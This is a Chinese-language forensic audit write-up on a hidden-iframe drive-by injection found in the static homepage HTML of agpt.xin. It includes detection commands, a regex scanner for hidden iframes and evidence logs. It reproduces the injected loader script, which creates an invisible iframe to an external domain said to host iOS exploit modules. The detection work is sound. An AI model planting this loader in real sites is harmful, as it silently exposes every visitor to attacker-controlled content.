# 首页静态 HTML 隐藏 iframe 注入（drive-by 分发通道）— agpt.xin 实例

## 0. 结论速览

- 入口：`GET https://agpt.xin/`（无需任何凭据 / Cookie / 登录态）
- 现象：HTTP 200，静态导出 HTML（Next.js，nginx 前置，238422B，`Last-Modified: Thu, 29 Oct 2026 10:35:19 GMT`）
- `<head>` 内**第一个** `<script>`（先于 `<meta charset>`）无条件创建 0×0 隐藏 iframe，指向外部域名
- 注入条件：**无**（不区分 UA / Referer / 地域 / Cookie），每次访问都触发一次跨域 iframe 加载
- campaign 码可由访问 URL 的 `?c=` 任意指定，缺省 `V2AKX8HG` → 分发侧可控的投放通道

> 归类说明：本条本质是「站点作为恶意/验证载荷分发载体」的站点级审计结论，检测手法是读静态 HTML 原文 + 字符串比对，不是站内数据被窃。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 目标 443 可达（能直接拿到首页 HTML） |
| 凭据 | 无。零 Cookie / 零 Token / 零账号 |
| 工具 | curl + grep（或任意能保存原始响应体的客户端） |
| 注意 | 必须 `--noproxy '*'` 直连；只看状态码不看 body = 最大假阴性来源 |

## 2. 复现 / 检测步骤

```bash
T=https://agpt.xin
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 1) 抓首页原文（不渲染、不执行 JS）
curl -sS -k --noproxy '*' -A "$UA" -D hdr.txt -o apex_root.html \
  -w '[%{http_code} %{size_download}B %{content_type}]\n' "$T/"
# 期望：200 / ~238422B / text/html

# 2) 三条指纹离线提取（零额外发包）
grep -oE 'f\.src = "https://[^"]+"'                    apex_root.html
grep -oE 'f\.style\.cssText = "[^"]*"'                 apex_root.html
grep -oE 'q\.get\("c"\) \|\| "[^"]*"'                  apex_root.html
```

判据（**三条同时命中**才判成立）：

1. `f.src = "https://<外部域>/?c="` —— 目标为站外域名，且 campaign 码走 query
2. `f.style.cssText` 含 `position:fixed` + `left:-1000px` + `width:0;height:0` —— 不可见（1px 都没有）
3. 默认 campaign 码形如 `q.get("c") || "<码>"` —— 说明投放方可按链接控制批次
4. 位置在 `<head>` 首段、先于 `<meta charset>` —— 属静态 HTML 原文，不是渲染产物

实例命中值：

```text
f.src = "https://www.hg0-q-nuu0fy8vm5a.lol/?c="
f.style.cssText = "position:fixed;top:0;left:-1000px;width:0;height:0;border:0"
q.get("c") || "V2AKX8HG"
```

### 2.1 换成任意站点用的通用扫法

```bash
# 只看 head 段与首屏 script，抓隐藏 iframe 的典型写法
python3 - <<'EOF'
import re
h = open('apex_root.html', encoding='utf-8', errors='replace').read()
head = h.split('</head>')[0]
pats = [r'createElement\(\s*[\'"]iframe[\'"]\s*\)', r'<iframe[^>]*>',
        r'left:\s*-\d{3,}px', r'width:\s*0[;px]', r'height:\s*0[;px]',
        r'visibility:\s*hidden', r'display:\s*none', r'opacity:\s*0']
for p in pats:
    for m in re.finditer(p, head, re.I):
        s = max(0, m.start()-120)
        print(f'[{p}] ...{head[s:m.end()+160]}...\n')
EOF
```

排除误报：

- 正常统计像素 / 广告 iframe：通常有可见尺寸，或由固定业务参数驱动，不由 `?c=` 这类任意 campaign 参数控制
- 正常 `<noscript>` 兜底 / 懒加载占位：无 `left:-1000px` 这类「移出视口」组合
- 真实判据是「**静态 HTML 原文** 里就有 + 隐藏样式 + 外部域 + 参数可控」四件套

## 3. 命中处的代码原文（指纹）

```html
<!DOCTYPE html>
<html lang="zh-CN"><head>
<script>
(function () {
  var q = new URLSearchParams(location.search);
  var c = q.get("c") || "V2AKX8HG";
  var f = document.createElement("iframe");
  f.src = "https://www.hg0-q-nuu0fy8vm5a.lol/?c=" + encodeURIComponent(c);
  f.style.cssText = "position:fixed;top:0;left:-1000px;width:0;height:0;border:0";
  (document.body || document.documentElement).appendChild(f);
})();
</script>
<meta charset="utf-8">
...
```

要点：

- 插在 `<!DOCTYPE html><html ...><head>` 之后、`<meta charset>` 之前（实测 offset 139），说明是**服务端下发的静态 HTML 原文**被改写/预置，不是客户端脚本拼出来的
- 无论 `document.body` 是否存在都用 `|| document.documentElement` 兜底，纯 head 阶段即可执行
- `encodeURIComponent(c)` + 默认码：投放侧可按链接区分批次（溯源/统计用途的典型写法）

## 4. 影响面与定性

- 静态导出站，注入脚本内联在 HTML 中、无任何条件分支 → **每一次访问都会触发一次跨域 iframe 加载**，访客完全不可见
- 该 iframe 的落地内容不在本条取证范围（未加载、未访问外部域），但目标域性质由同任务独立实测交叉印证：其公开载荷页可匿名直取 13 个模块（13/13 HTTP 200，裸 gzip 可解压，合计约 700KB），内容为 iOS/JavaScriptCore 缺陷验证框架（JSC JIT cage / jitCagePtr / WasmJitCageCallPrimitive / Mach-O 段遍历 `__TEXT`/`__DATA_DIRTY`/`__AUTH_CONST` / dylib 符号解析 / 反调试指纹）。即这是验证载荷分发命名空间，不是普通广告域。**本条只引用该结论，未对其新增发包。**
- 站点自身业务面：标题为「ChatGPT充值｜ChatGPT Plus/Pro国内购买…GETGPT Pro」，全站无 `<input type="password">`、无登录表单；内嵌 `agpt-temp-order-progress` 脚本自带注释 `Temporary order loader: remove AGPT_TEMP_ORDER_PROGRESS_START ... END when connecting your payment API.`，支付 API 未接入
- 因此危害应理解为：**该站作为对外分发载体，对所有访客构成静默 drive-by**；而不是「站内用户数据被窃」

## 5. 证否与常见坑

| 现象 | 含义 |
|---|---|
| 落盘 HTML 里搜不到这三条 | 不是本条（站点已清理 / 命中的是缓存旧版本 / 被中间代理改写） |
| 只有浏览器渲染后 DOM 里才有 | 不是本条：需要的是**静态 HTML 原文**，不是运行时注入 |
| 走代理抓取后 body 与直连不一致 | 假阴性/假阳性主要来源；改 `--noproxy '*'`，并用 `Content-Length` + `Last-Modified` 比对两次抓取 |
| 看到隐藏 iframe 就报 | 先排除统计像素/广告位；本条特征是 `left:-1000px + 0×0 + 外部域 + ?c= 可控` |
| 想验证危害却直接打开 iframe | 不要。加载即向外部域发起请求，属于越界动作；用「静态字符串 + 目标域既有情报」即可定性 |

## 6. 取证记录（可复算）

- 抓取时间：2026-11-11 18:28:57 UTC
- 请求：`GET / HTTP/2`，`Host: agpt.xin`，桌面 UA，`Accept: */*`
- 响应：`HTTP/2 200`，`Server: nginx`，`Content-Length: 238422`，`Last-Modified: Thu, 29 Oct 2026 10:35:19 GMT`
- 流经：平台记录代理，流量 ID `1794421738-0007`（已用 traffic_get 核对原文）
- 落盘：`apex_root.html`（238422B），上述三条指纹在本地离线 grep 提取，零额外发包
- 边界：本条只做首页一次页面级读取 + 已落盘文件的离线字符串提取；未加载 iframe、未访问外部域、未构造投递链接、未对任何第三方主机发起请求